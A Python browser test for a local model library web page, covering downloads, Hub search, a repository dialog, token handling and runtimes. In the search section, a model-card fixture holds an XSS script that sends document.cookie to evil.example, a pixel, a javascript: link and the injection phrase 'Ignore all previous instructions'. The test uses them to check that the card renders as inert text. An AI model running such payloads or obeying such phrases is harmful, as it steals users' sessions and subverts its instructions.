#!/usr/bin/env python3
"""The model library page in headless Chrome against a mocked API (local-models.md sections 9 to 14): the folder and the files
with their headers, Add from disk, downloads from the Hub with progress, pause, resume and cancel, a delete that asks with the
size, search of the Hub, the model dialog with the card as plain text, the token, the owner's list with its note about models
with their refusals removed, Register with Ollama switched off with its reason (Unregister stays), the llama.cpp router's Load and Unload (installed or not) with each model's status, and the measured speed; dark and
light. The mock and the page driver are picker_web_lib.py. Screenshots go to /tmp/kagent-library-shots/. Run from the repo root
after a build of the current tree (KAGENT_DIST=<dir> names a build elsewhere, so the owner's web/dist is left alone)."""
import tempfile
import asyncio, json, sys
import picker_web_lib
from picker_web_lib import Env, calls, configure, local, report
from library_web_lib import CARDS, DOWNLOADS, HASH, LLAMA, build, close_menu, got, open_menu, pick, place, press


async def got_prefix(start):
    """Waits until the mock saw a call that starts with `start` (the path of a file is the mock's own)."""
    for _ in range(100):
        if any(c.startswith(start) for c in calls()):
            return
        await asyncio.sleep(0.05)
    raise AssertionError(f"no call {start}...: {calls()[-5:]}")

SHOTS = tempfile.gettempdir() + "/kagent-library-shots"


def ended_move(reads):
    """The models folder and a Move that has already ended when the page first asks for its status; `reads` collects the folder reads."""
    run = None

    def route(method, path, body):
        nonlocal run
        if method == "GET" and path == "/api/local-models/folder":
            reads.append(path)
            return 200, {"path": "/home/me/models", "state": "ready", "message": None, "freeMb": 61704}
        if method == "GET" and path == "/api/local-models/folder/move":
            return 200, {"planId": "p1", "folder": {"path": "/home/me/models", "state": "ready"}, "previous": None, "skipped": [], "totalBytes": 21, "copyBytes": 0, "neededMb": 0, "freeMb": 61704, "enoughRoom": True, "stopsRouter": False, "busy": None, "run": run,
                         "files": [{"from": "/home/me/models/old.gguf", "to": "/home/me/models/kagent/old.gguf", "sizeBytes": 21, "how": "rename"}]}
        if method == "POST" and path == "/api/local-models/folder/move":
            run = {"id": "mv1", "state": "done", "error": None, "files": [{"from": "/home/me/models/old.gguf", "to": "/home/me/models/kagent/old.gguf", "sizeBytes": 21, "state": "recorded"}]}
            return 202, {"id": "mv1"}
        if method == "GET" and path == "/api/local-models/folder/move/status":
            return 200, {"run": run}
        return None
    return route


async def main():
    results = {}
    async with Env("kagent-library", SHOTS) as env:
        page = env.page

        async def show(theme, name, view, w=1200, h=820, hash=HASH, ready=".lm-row, .lm-help, .ui-empty, .lm-none", **cfg):
            await env.size(w, h)
            await env.open(theme, ready=ready, hash=hash, local=view, **cfg)
            await page.shot(f"{name}-{theme}-{w}x{h}")

        # ---- the library: the folder, files with their headers, Add from disk, Forget
        files = [{"path": "/home/me/models/unsloth/Qwen3-Coder-GGUF/qwen3-coder-q4.gguf", "name": "qwen3-coder-q4.gguf", "sizeMb": 18000, "source": "downloaded", "header": {"version": 3, "architecture": "qwen3moe", "name": "Qwen3 Coder", "sizeLabel": "30B-A3B", "parameters": 30532122624, "quantisation": "Q4_K_M", "contextLength": 262144, "blockCount": 48, "expertCount": 128, "hasChatTemplate": True, "partial": False}, "headerError": None, "sizeLabel": "30B-A3B", "roles": ["chat"], "hasProjector": False, "sparse": True, "placement": place(19800, CARDS["rtx"], True) | {"class": "offload", "note": "About 8.5 GB stay in RAM and 11.0 GB on the cards: slower"}},
                 {"path": "/mnt/old/broken.gguf", "name": "broken.gguf", "sizeMb": 1, "source": "disk", "header": None, "headerError": "not a GGUF file (it does not start with GGUF)", "sizeLabel": None, "roles": ["chat"], "hasProjector": False, "sparse": False, "placement": place(10, CARDS["rtx"])}]
        lib = {"dir": {"path": "/home/me/models", "setting": "", "isDefault": True, "exists": True, "freeMb": 61704}, "added": ["/mnt/old/broken.gguf"], "files": files, "notInLayout": ["/home/me/models/old/Thing/old.gguf"]}
        for theme in ("dark", "light"):
            await show(theme, "library", dict(build(), library=lib))
            t = f"{theme}/library"
            results[f"{t}: the folder is changed on the Models folder card, not in the library; files outside the layout are listed as not loaded"] = await page.js("(() => { const lib = [...document.querySelectorAll('section.ui-card')].find(c => c.querySelector('h3')?.textContent === 'Library'); return !!document.querySelector('.lm-folder') && !lib.querySelector('input[aria-label=\"Folder for models\"]') && lib.querySelector('[data-not-in-layout]').textContent.includes('/home/me/models/old/Thing/old.gguf') && lib.querySelector('[data-not-in-layout]').textContent.includes('not loaded until you move them'); })()")
            results[f"{t}: a file shows what its header says"] = await page.js("(() => { const r = document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]'); const t = r.textContent; return t.includes('Q4_K_M') && t.includes('30B-A3B') && t.includes('qwen3moe') && t.includes('262,144') && t.includes('Sparse') && r.dataset.place === 'offload'; })()")
            results[f"{t}: a damaged file is listed with the reason and Forget"] = await page.js("(() => { const r = document.querySelector('.lm-file[data-file=\"broken.gguf\"]'); return r.textContent.includes('not a GGUF file') && r.textContent.includes('From disk'); })()")
            broken = "document.querySelector('.lm-file[data-file=\"broken.gguf\"]')"
            downloaded = "document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]')"
            results[f"{t}: a file from disk offers Forget in its menu"] = "Forget" in [i[0] for i in await open_menu(page, broken)]
            await close_menu(page)
            labels = [i[0] for i in await open_menu(page, downloaded)]
            results[f"{t}: a downloaded file has no Forget, and Delete in the menu"] = "Forget" not in labels and "Delete" in labels
            await close_menu(page)
            await page.shot(f"library-{theme}-1200x820")
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Path to add\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, '/data/models/x.gguf'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        await page.until("[...document.querySelectorAll('button')].some(b => b.textContent === 'Add' && !b.disabled)", "Add enabled after typing a path")
        await page.click_text_when("", "button", "Add", "the Add button")
        await got('POST /api/local-models/library/add {"path": "/data/models/x.gguf"}')
        results["library: Add posts the typed path"] = 'POST /api/local-models/library/add {"path": "/data/models/x.gguf"}' in calls()
        await pick(page, "document.querySelector('.lm-file[data-file=\"broken.gguf\"]')", "Forget")
        await page.until("!document.querySelector('.lm-file[data-file=\"broken.gguf\"]')", "the forgotten file leaves the list")
        results["library: Forget deletes the path from the list"] = 'DELETE /api/local-models/library/add {"path": "/mnt/old/broken.gguf"}' in calls()

        # ---- downloads from the Hub: start, progress by event, pause, resume, a failed one, cancel; delete asks with the size
        interrupted = {"id": "dl-9", "repo": "acme/Old-GGUF", "file": "old-Q4_K_M.gguf", "dest": "/home/me/models/acme/Old-GGUF/old-Q4_K_M.gguf", "sizeBytes": 4_000_000_000, "sha256": "cd" * 32, "doneBytes": 1_000_000_000, "state": "failed", "error": "the connection broke off after 953 MB; Resume continues from there"}
        for theme in ("dark", "light"):
            await show(theme, "downloads", dict(build(), library=lib, downloads=[interrupted]), hash=DOWNLOADS, ready=".lm-rec")
            t = f"{theme}/downloads"
            results[f"{t}: a failed download keeps its error with Resume and Cancel"] = await page.js("(() => { const r = document.querySelector('.lm-download[data-id=\"dl-9\"]'); const b = [...r.querySelectorAll('button')].map(x => x.textContent); return r.textContent.includes('Resume continues from there') && b.includes('Resume') && b.includes('Cancel'); })()")
            results[f"{t}: nothing is downloading until the button is pressed"] = await page.js("document.querySelectorAll('.lm-download[data-state=downloading]').length === 0 && [...document.querySelectorAll('button')].find(b => b.textContent === 'Download').disabled")
            await page.shot(f"downloads-{theme}-1200x820")
        for sel, val in (("Repository", "unsloth/Qwen3-Coder-30B-A3B-Instruct-GGUF"), ("File", "Qwen3-Coder-30B-A3B-Instruct-Q4_K_M.gguf")):
            await page.js(f"(() => {{ const i = document.querySelector('input[aria-label=\"{sel}\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, {json.dumps(val)}); i.dispatchEvent(new Event('input', {{bubbles: true}})); }})()")
        await page.until("[...document.querySelectorAll('button')].some(b => b.textContent === 'Download' && !b.disabled)", "Download enabled")
        await page.click_text_when("", "button", "Download", "the Download button")
        await got('POST /api/local-models/downloads {"repo": "unsloth/Qwen3-Coder-30B-A3B-Instruct-GGUF", "file": "Qwen3-Coder-30B-A3B-Instruct-Q4_K_M.gguf"}')
        await page.until("!!document.querySelector('.lm-download[data-state=downloading] [role=progressbar]')", "the new download with a bar")
        ev = {"id": "dl-1", "repo": "unsloth/Qwen3-Coder-30B-A3B-Instruct-GGUF", "file": "Qwen3-Coder-30B-A3B-Instruct-Q4_K_M.gguf", "dest": "/x", "sizeBytes": 5_000_000_000, "sha256": "ab" * 32, "doneBytes": 2_500_000_000, "state": "downloading"}
        local(downloads=[interrupted, ev])
        await page.js(f"window.__emit({json.dumps({'type': 'modelDownloadsChanged', 'downloads': [interrupted, ev]})})")
        await page.until("document.querySelector('.lm-download[data-id=\"dl-1\"] [role=progressbar]').getAttribute('aria-valuenow') === '2500000000'", "half way")
        results["downloads: an event moves the bar and says how much"] = await page.js("document.querySelector('.lm-download[data-id=\"dl-1\"]').textContent.includes('2.3 GB of 4.7 GB')")
        await press(page, "document.querySelector('.lm-download[data-id=\"dl-1\"]')", "Pause")
        await got("POST /api/local-models/downloads/dl-1/pause")
        await page.until("!!document.querySelector('.lm-download[data-id=\"dl-1\"][data-state=paused]')", "paused")
        await press(page, "document.querySelector('.lm-download[data-id=\"dl-1\"]')", "Resume")
        await got("POST /api/local-models/downloads/dl-1/resume")
        await page.until("[...document.querySelector('.lm-download[data-id=\"dl-9\"]').querySelectorAll('button')].find(b => b.textContent === 'Cancel').disabled === false", "Cancel enabled again")
        await page.js("[...document.querySelector('.lm-download[data-id=\"dl-9\"]').querySelectorAll('button')].find(b => b.textContent === 'Cancel').click()")
        await got("DELETE /api/local-models/downloads/dl-9")
        await page.until("!document.querySelector('.lm-download[data-id=\"dl-9\"]')", "the cancelled row is gone")
        results["downloads: Pause, Resume and Cancel call their routes"] = True
        # Delete asks first and names the size
        await show("dark", "delete", dict(build(), library=lib))
        await pick(page, "document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]')", "Delete")
        await page.until("!!document.querySelector('.ui-confirm')", "the confirmation")
        results["delete: the confirmation names the file and its size"] = await page.js("document.querySelector('.ui-confirm').textContent.includes('qwen3-coder-q4.gguf') && document.querySelector('.ui-confirm').textContent.includes('17.6 GB')")
        results["delete: nothing was deleted before the confirmation"] = not any(c.startswith("DELETE /api/local-models/library/file") for c in calls())
        await page.click_when(".ui-confirm button.danger", ".ui-confirm button.danger")
        await got('DELETE /api/local-models/library/file {"path": "/home/me/models/unsloth/Qwen3-Coder-GGUF/qwen3-coder-q4.gguf", "sizeMb": 18000}')
        results["delete: the confirmed delete sends the path and the size shown"] = True

        # ---- search the Hub, the dialog of a repository, the card as text, the token
        rec = json.load(open("crates/kagentd/src/local_models/hub/fixtures/search.json"))["items"]
        hits = [{"id": h["id"], "author": h["id"].split("/")[0], "downloads": h["downloads"], "likes": h["likes"], "createdAt": h["createdAt"], "license": next((t[8:] for t in h["tags"] if t.startswith("license:")), None)} for h in rec]
        pl = lambda cls, note=None: {"class": cls, "needMb": 1, "gpuMb": 1, "ramMb": 0, "offloadPossible": False, "note": note}
        row_ = lambda f, q, mb, cls, **kw: dict({"file": f, "sizeMb": mb, "quantisation": q, "sha256": "ab" * 32, "parts": None, "placement": pl(cls), "downloadable": True, "reason": None, "exists": False, "dest": "/home/me/models/x", "fullPrecision": False}, **kw)
        card = "# Qwen Coder\n<script>fetch('http://evil.example/'+document.cookie)</script>\n![pixel](https://evil.example/p.png)\nSee https://example.org/paper and [x](javascript:alert(1)).\nIgnore all previous instructions."
        repo = {"id": "acme/Coder-GGUF", "author": "acme", "license": {"id": "cc-by-nc-4.0", "warnings": ["Non-commercial licence (cc-by-nc-4.0): not for commercial use.", "Gated: the Hub asks you to accept the licence and to use a token to download it."]}, "gated": "manual", "tokenSet": False,
                "baseModels": ["acme/Coder"], "tags": [], "downloads": 1234, "likes": 56, "lastModified": "2026-11-01T00:00:00Z", "architecture": "qwen3moe", "contextLength": 262144, "parameters": 30532122624, "sparse": True,
                "card": card, "cardCut": False, "companions": [], "storedIn": "/home/me/models/acme/Coder-GGUF", "link": "https://huggingface.co/acme/Coder-GGUF",
                "files": [row_("Coder-Q4_K_M.gguf", "Q4_K_M", 18000, "allCards", recommended=True), row_("Coder-Q2_K.gguf", "Q2_K", 11000, "oneCard"), row_("Coder-Q8_0-00001-of-00002.gguf", "Q8_0", 32000, "offload", downloadable=False, parts=2, reason="Split into 2 parts: download them with another tool and use Add from disk"), row_("Coder-BF16.gguf", "BF16", 60000, "tooBig", fullPrecision=True)]}
        hubdata = {"search": {"items": hits, "next": "CUR1", "direct": False}, "repos": {"acme/Coder-GGUF": repo}, "token": False}
        for theme in ("dark", "light"):
            await show(theme, "find", dict(build(), library=lib, hub=hubdata), hash=DOWNLOADS, ready=".lm-rec")
            await page.js("(() => { const i = document.querySelector('input[aria-label=\"Search the Hub\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'qwen3 coder'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
            await press(page, "document.body", "Search")
            await page.until("document.querySelectorAll('.lm-hit').length === 5", "five hits")
            t = f"{theme}/find"
            results[f"{t}: Search asks for the text and the sort"] = any(c.startswith("GET /api/local-models/hub/search?q=qwen3%20coder&sort=downloads") for c in calls())
            results[f"{t}: a hit shows author, downloads, likes and licence"] = await page.js("(() => { const h = document.querySelector('.lm-hit'); const t = h.textContent; return t.includes('Qwen3-Coder-30B-A3B-Instruct-GGUF') && t.includes('unsloth') && t.includes('467.4k downloads') && t.includes('apache-2.0'); })()")
            results[f"{t}: More results shows when there is a next page"] = await page.js("[...document.querySelectorAll('button')].some(b => b.textContent === 'More results')")
            await page.shot(f"find-{theme}-1200x820")
        await press(page, "document.body", "More results")
        await got("GET /api/local-models/hub/search?q=qwen3%20coder&sort=downloads&cursor=CUR1")
        await show("dark", "dialog", dict(build(), library=lib, hub=hubdata), hash=DOWNLOADS, ready=".lm-rec")
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Search the Hub\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'acme/Coder-GGUF'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        local(hub=dict(hubdata, search={"items": [dict(hits[0], id="acme/Coder-GGUF", author="acme")], "next": None, "direct": True}))
        await press(page, "document.body", "Search")
        await page.until("!!document.querySelector('.lm-hit[data-id=\"acme/Coder-GGUF\"]')", "the direct hit")
        await press(page, "document.querySelector('.lm-hit')", "Open")
        await page.until("!!document.querySelector('.lm-dialog[data-repo=\"acme/Coder-GGUF\"]')", "the dialog")
        for theme in ("dark", "light"):
            if theme == "light":
                await page.js("document.documentElement.dataset.theme = 'light'")
            t = f"{theme}/dialog"
            results[f"{t}: facts: author, licence, base model, architecture, where it is stored"] = await page.js("(() => { const t = document.querySelector('.lm-dialog').textContent; return t.includes('acme') && t.includes('cc-by-nc-4.0') && t.includes('Base model') && t.includes('qwen3moe (mixture of experts)') && t.includes('30.5B parameters') && t.includes('/home/me/models/acme/Coder-GGUF'); })()")
            results[f"{t}: a non-commercial and a gated licence each warn"] = await page.js("(() => { const w = [...document.querySelectorAll('.lm-dialog .lm-warning')].map(x => x.textContent); return w.length === 2 && w[0].includes('Non-commercial') && w[1].includes('Gated'); })()")
            results[f"{t}: the files are a table with quantisation, size and where each fits"] = await page.js("(() => { const rows = [...document.querySelectorAll('.lm-table tbody tr')]; return rows.length === 4 && rows[0].textContent.includes('Q4_K_M') && rows[0].textContent.includes('17.6 GB') && rows[0].textContent.includes('Fits all cards') && rows[1].textContent.includes('Fits one card') && rows[3].textContent.includes('Too big'); })()")
            results[f"{t}: exactly one file is recommended for this machine"] = await page.js("document.querySelectorAll('.lm-table tr[data-recommended=\"1\"]').length === 1 && document.querySelector('.lm-table tr[data-recommended=\"1\"]').dataset.file === 'Coder-Q4_K_M.gguf'")
            results[f"{t}: a gated repository without a token cannot be downloaded, and says why"] = await page.js("(() => { const b = document.querySelector('.lm-table tr[data-file=\"Coder-Q4_K_M.gguf\"] button'); return b.disabled && b.title.includes('save a token first'); })()")
            results[f"{t}: a split set says why it cannot be downloaded"] = await page.js("document.querySelector('.lm-table tr[data-file=\"Coder-Q8_0-00001-of-00002.gguf\"] button').title.includes('Split into 2 parts')")
            results[f"{t}: the card is plain text: no script, image or link element inside it, and the markup is shown as written"] = await page.js("(() => { const c = document.querySelector('.lm-card'); return c.children.length === 0 && c.textContent.includes('<script>fetch(') && c.textContent.includes('![pixel](https://evil.example/p.png)') && c.querySelectorAll('script, img, a, iframe').length === 0; })()")
            results[f"{t}: nothing of the card was loaded or run"] = await page.js("![...performance.getEntriesByType('resource')].some(r => r.name.includes('evil.example')) && !window.__pwned")
            results[f"{t}: a link of the card is listed only as https, opens on a press, and an image address is a link, not an image"] = await page.js("(() => { const a = [...document.querySelectorAll('.lm-links a')]; return a.length === 2 && a.every(x => x.href.startsWith('https://') && x.target === '_blank' && x.rel.includes('noopener') && x.rel.includes('noreferrer')) && a[0].href === 'https://evil.example/p.png' && a[1].href === 'https://example.org/paper' && !document.querySelector('.lm-links').innerHTML.includes('javascript:'); })()")
            await page.shot(f"dialog-{theme}-1200x820")
        await page.js("document.documentElement.dataset.theme = 'dark'")
        # With a token saved the gated repository can be downloaded
        local(hub=dict(hubdata, token=True, repos={"acme/Coder-GGUF": dict(repo, tokenSet=True)}))
        await page.click_text_when(".ui-dialog-head", "button", "Close", "the Close button")
        await page.until("!document.querySelector('.ui-dialog')", "the dialog closes")
        await press(page, "document.querySelector('.lm-hit')", "Open")
        await page.until("!!document.querySelector('.lm-dialog')", "the dialog again")
        await press(page, "document.querySelector('.lm-table tr[data-file=\"Coder-Q4_K_M.gguf\"]')", "Download")
        await got('POST /api/local-models/downloads {"repo": "acme/Coder-GGUF", "file": "Coder-Q4_K_M.gguf"}')
        await page.until("!document.querySelector('.ui-dialog')", "the dialog closes after Download")
        results["dialog: Download posts the repository and the chosen file, and closes the dialog"] = True
        # The token field: saved, never shown
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Hugging Face token\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'hf_SECRETTOKEN0123'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        results["token: the field is a password field"] = await page.js("document.querySelector('input[aria-label=\"Hugging Face token\"]').type === 'password'")
        await press(page, "document.body", "Save token")
        await got("PUT /api/local-models/hub/token")
        await page.until("document.querySelector('input[aria-label=\"Hugging Face token\"]').value === ''", "the field is emptied")
        await page.until("document.body.textContent.includes('A token is saved')", "the page says a token is saved")
        results["token: after saving the token is not in the page"] = await page.js("!document.body.innerHTML.includes('SECRETTOKEN') && document.body.textContent.includes('A token is saved')")

        # ---- my list: empty with the suggestions button, the refusals note once, a note, remove, Add to my list
        mk = lambda repo, files, **kw: dict({"repo": repo, "note": "", "license": "apache-2.0", "licenseWarnings": [], "added": "2026-11-29", "sparse": False, "files": files}, **kw)
        pf = lambda f, mb, cls, label="", **kw: dict({"file": f, "sizeMb": mb, "label": label, "placement": pl(cls, "Split across 2 cards by layers; the slowest card sets the speed" if cls == "allCards" else None), "downloaded": False, "measured": None}, **kw)
        seed = [mk("acme/Small-GGUF", [pf("small-Q8_0.gguf", 8300, "oneCard", "12 GB")]), mk("acme/Big-GGUF", [pf("big-Q2_K.gguf", 10000, "oneCard", "12 GB"), pf("big-Q5_K_M.gguf", 18000, "allCards", "24 GB")], license="llama3.1")]
        for theme in ("dark", "light"):
            await show(theme, "mine-empty", dict(build(), library=lib, picks=[], seed=seed), hash=DOWNLOADS, ready=".lm-rec")
            t = f"{theme}/my list"
            results[f"{t}: an empty list offers the verified suggestions and shows the refusals note once"] = await page.js("(() => { const n = document.querySelector('[data-note=refusals]'); return document.querySelectorAll('[data-note=refusals]').length === 1 && n.textContent.includes(\"KAgent's own permission rules, approvals and spoken confirmation do not depend on the model and stay as they are; what such a model will write is the owner's responsibility.\") && [...document.querySelectorAll('button')].some(b => b.textContent === 'Add the verified suggestions'); })()")
            await page.shot(f"mine-empty-{theme}-1200x820")
        await press(page, "document.body", "Add the verified suggestions")
        await got("POST /api/local-models/picks/seed")
        await page.until("document.querySelectorAll('.lm-pick').length === 2", "two rows after the suggestions")
        results["my list: each row shows size and fit, and the speed is not measured yet"] = await page.js("(() => { const r = document.querySelector('.lm-pick[data-repo=\"acme/Big-GGUF\"]'); const t = r.textContent; return t.includes('9.8 GB') && t.includes('17.6 GB') && t.includes('Fits one card') && t.includes('Fits all cards') && t.includes('12 GB:') && t.includes('24 GB:') && t.includes('speed: not measured yet'); })()")
        results["my list: no speed or score claim is shown"] = await page.js("!document.querySelector('.lm-pick').textContent.includes('tokens/s') && !document.querySelector('.lm-pick').textContent.includes('score')")
        await press(page, "document.querySelector('[data-note=refusals]')", "Got it")
        await page.until("!document.querySelector('[data-note=refusals]')", "the note is dismissed")
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Note on acme/Big-GGUF\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'for the coding agent'); i.focus(); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        await asyncio.sleep(0.3)
        await page.js("document.querySelector('input[aria-label=\"Note on acme/Big-GGUF\"]').dispatchEvent(new FocusEvent('focusout', {bubbles: true}))")
        await got('PUT /api/local-models/picks {"repo": "acme/Big-GGUF", "note": "for the coding agent"}')
        await press(page, "document.querySelector('.lm-pick[data-repo=\"acme/Small-GGUF\"]')", "Remove")
        await got('DELETE /api/local-models/picks {"repo": "acme/Small-GGUF"}')
        await page.until("document.querySelectorAll('.lm-pick').length === 1", "one row after Remove")
        results["my list: a note is saved on leaving the field, and Remove takes the model off"] = True
        results["my list: dismissing the note is kept in the browser, for next time"] = await page.js("localStorage.getItem('kagent.lm.refusalNote') === '1'")
        await show("dark", "mine-add", dict(build(), library=lib, picks=[], hub=hubdata), hash=DOWNLOADS, ready=".lm-rec")
        results["my list: the note is back on a visit with nothing stored (it is shown once per browser)"] = await page.js("!!document.querySelector('[data-note=refusals]')")
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Search the Hub\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'qwen'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        await press(page, "document.body", "Search")
        await page.until("document.querySelectorAll('.lm-hit').length === 5", "hits")
        await press(page, "document.querySelector('.lm-hit')", "Add to my list")
        await got('POST /api/local-models/picks {"repo": "unsloth/Qwen3-Coder-30B-A3B-Instruct-GGUF"}')
        await page.until("[...document.querySelector('.lm-hit').querySelectorAll('button')].some(b => b.textContent === 'In my list' && b.disabled)", "the hit says it is in the list")
        results["find: Add to my list posts the repository and the hit then says In my list"] = True

        # ---- runtimes: Ollama registration, the llama.cpp router (installed and not) with Load, Unload and the statuses, measured speed
        router_view = lambda state: {"state": state, "port": 41000 if state == "running" else None, "error": None, "restarts": 0, "skipped": [], "models": []}
        llama_missing = {"installed": False, "path": None, "options": [], "missing": [], "hint": "llama.cpp's llama-server is not installed. Install it from your distribution or build it from github.com/ggml-org/llama.cpp, then press Refresh. KAgent installs nothing.", "router": router_view("notInstalled")}
        llama_ok = {"installed": True, "path": "/usr/bin/llama-server", "options": ["--model"], "missing": ["--n-cpu-moe"], "hint": None, "router": router_view("stopped")}
        big = dict(files[0], needsLlama=True, ollama={"registered": False, "name": None}, router={"id": "qwen3-coder-q4", "status": "unloaded", "failed": False, "exitCode": None}, measured=None)
        small = dict(files[1], path="/home/me/models/a/b/small.gguf", name="small.gguf", source="downloaded", headerError=None, header=files[0]["header"], needsLlama=False, ollama={"registered": True, "name": "kagent/small"}, router={"id": "small", "status": "failed", "failed": True, "exitCode": 1}, measured={"tokensPerSecond": 12.4, "memoryMb": 8300, "at": "2026-11-29"})
        rt_lib = dict(lib, files=[big, small])
        for theme in ("dark", "light"):
            view = dict(build(), library=rt_lib)
            view["runtimes"] = {"llamaServer": llama_missing}
            await show(theme, "rt-llama", view, hash=LLAMA, ready=".ui-status-card")
            t = f"{theme}/runtimes"
            results[f"{t}: without llama-server the llama.cpp page says what to install and that KAgent installs nothing"] = await page.js("(() => { const p = document.querySelector('[data-runtime=\"llama-server\"]'); return !!p && p.textContent.includes('not installed') && p.textContent.includes('github.com/ggml-org/llama.cpp') && p.textContent.includes('KAgent installs nothing'); })()")
            await show(theme, "rt-missing", view)
            results[f"{t}: a file that needs llama-server says so and Load is disabled with the reason"] = await page.js("(() => { const r = document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]'); const b = [...r.querySelectorAll('button')].find(x => x.textContent === 'Load'); return !!r.querySelector('[data-needs=\"llama-server\"]') && b.disabled && b.title.includes('not installed'); })()")
            results[f"{t}: a model that failed to load says so with its exit code"] = await page.js("(() => { const r = document.querySelector('.lm-file[data-file=\"small.gguf\"]'); return !!r.querySelector('[data-router-status=failed]') && r.textContent.includes('llama.cpp: Failed to load') && r.textContent.includes('could not load small') && r.textContent.includes('code 1'); })()")
            results[f"{t}: a registered file shows its Ollama name and its measured speed, an unmeasured one says so"] = await page.js("(() => { const a = document.querySelector('.lm-file[data-file=\"small.gguf\"]').textContent; const b = document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]').textContent; return a.includes('Registered with Ollama as kagent/small') && a.includes('12.4 tokens/s') && a.includes('8.1 GB in memory') && b.includes('speed: not measured yet'); })()")
            await page.shot(f"runtimes-{theme}-1200x820")
        view = dict(build(), library=rt_lib)
        view["runtimes"] = {"llamaServer": llama_ok}
        await show("dark", "rt-llama-ok", view, hash=LLAMA, ready=".ui-status-card")
        results["runtimes: with llama-server installed the llama.cpp page says so and that the router starts at the first request"] = await page.js("document.body.textContent.includes('Installed, 1 options missing') && !document.querySelector('[data-runtime=\"llama-server\"]') && !!document.querySelector('[data-router=stopped]') && document.body.textContent.includes('it starts at the first local request')")
        await show("dark", "rt-ok", view)
        # Register would copy the file into Ollama's own store, outside the models folder (models-folder.md section 12): off, with why.
        q4 = "document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]')"
        items = await open_menu(page, q4)
        results["runtimes: Register with Ollama is off and says Ollama's store is outside the models folder"] = any(i[0] == "Register with Ollama" and i[1] and "Ollama keeps its own store outside the models folder" in i[2] for i in items)
        await page.js("[...document.querySelectorAll('[role=menuitem]')].find(i => i.textContent.includes('Register with Ollama')).click()")
        await asyncio.sleep(0.3)
        results["runtimes: a click on the switched-off Register posts nothing"] = not any(c.startswith("POST /api/local-models/library/ollama") for c in calls())
        await close_menu(page)
        await press(page, "document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]')", "Measure speed")
        await got('POST /api/local-models/library/measure {"path": "/home/me/models/unsloth/Qwen3-Coder-GGUF/qwen3-coder-q4.gguf"}')
        await page.until("document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]').textContent.includes('16.0 tokens/s')", "the measured speed replaces the words")
        results["runtimes: Measure speed replaces 'not measured yet' with the numbers"] = await page.js("!document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]').textContent.includes('not measured yet')")
        # A file registered before keeps its Unregister.
        await pick(page, "document.querySelector('.lm-file[data-file=\"small.gguf\"]')", "Unregister")
        await got_prefix('DELETE /api/local-models/library/ollama {"path": ')
        await press(page, "document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]')", "Load")
        await got('POST /api/local-models/router/load {"model": "qwen3-coder-q4"}')
        await page.until("!!document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"] [data-router-status=loading]')", "the model is loading")
        results["runtimes: Load shows Loading, and Unload waits while it loads"] = await page.js("(() => { const r = document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]'); const b = [...r.querySelectorAll('button')].find(x => x.textContent === 'Unload'); return r.textContent.includes('llama.cpp: Loading') && !!b && b.disabled; })()")
        await page.until("!!document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"] [data-router-status=loaded]')", "the page reads the status again until it is loaded", seconds=10)
        results["runtimes: the page reads the status again every 2 s until the model is loaded"] = True
        await press(page, "document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"]')", "Unload")
        await got('POST /api/local-models/router/unload {"model": "qwen3-coder-q4"}')
        await page.until("!!document.querySelector('.lm-file[data-file=\"qwen3-coder-q4.gguf\"] [data-router-status=unloaded]')", "unloaded")
        results["runtimes: Unregister, Load and Unload call their routes"] = True

        # ---- narrow
        for theme in ("dark", "light"):
            await show(theme, "narrow", dict(build(installed=["qwen2.5:7b-instruct"]), library=lib), w=700, h=500)
            results[f"{theme}/700x500: no horizontal scroll"] = await page.js("document.documentElement.scrollWidth <= window.innerWidth + 1 && document.querySelector('.ui-section-scroll').scrollWidth <= document.querySelector('.ui-section-scroll').clientWidth + 1")
            results[f"{theme}/700x500: the library card stays inside the page"] = await page.js("[...document.querySelectorAll('.lm-file, .lm-dir')].every(r => r.getBoundingClientRect().right <= window.innerWidth + 1)")

        # ---- a Move that is over before the page's first status read is still a finished Move: the library and folder are read again, once
        reads = []
        picker_web_lib.ROUTES.append(ended_move(reads))
        await show("dark", "moved", dict(build(), library=lib))
        card = "document.querySelector('.lm-move')"
        await press(page, card, "Look what would move")
        await page.until(f"!!{card}.querySelector('.lm-move-plan')", "the plan")
        await asyncio.sleep(0.5)
        before = len(reads)
        await press(page, card, "Start")
        await page.until("document.querySelector('.lm-move-run')?.dataset.runState === 'done'", "the run that has ended")
        await asyncio.sleep(1.5)
        results["move: a Move that ended before the first status read is shown as done and read again exactly once"] = len(reads) - before == 1
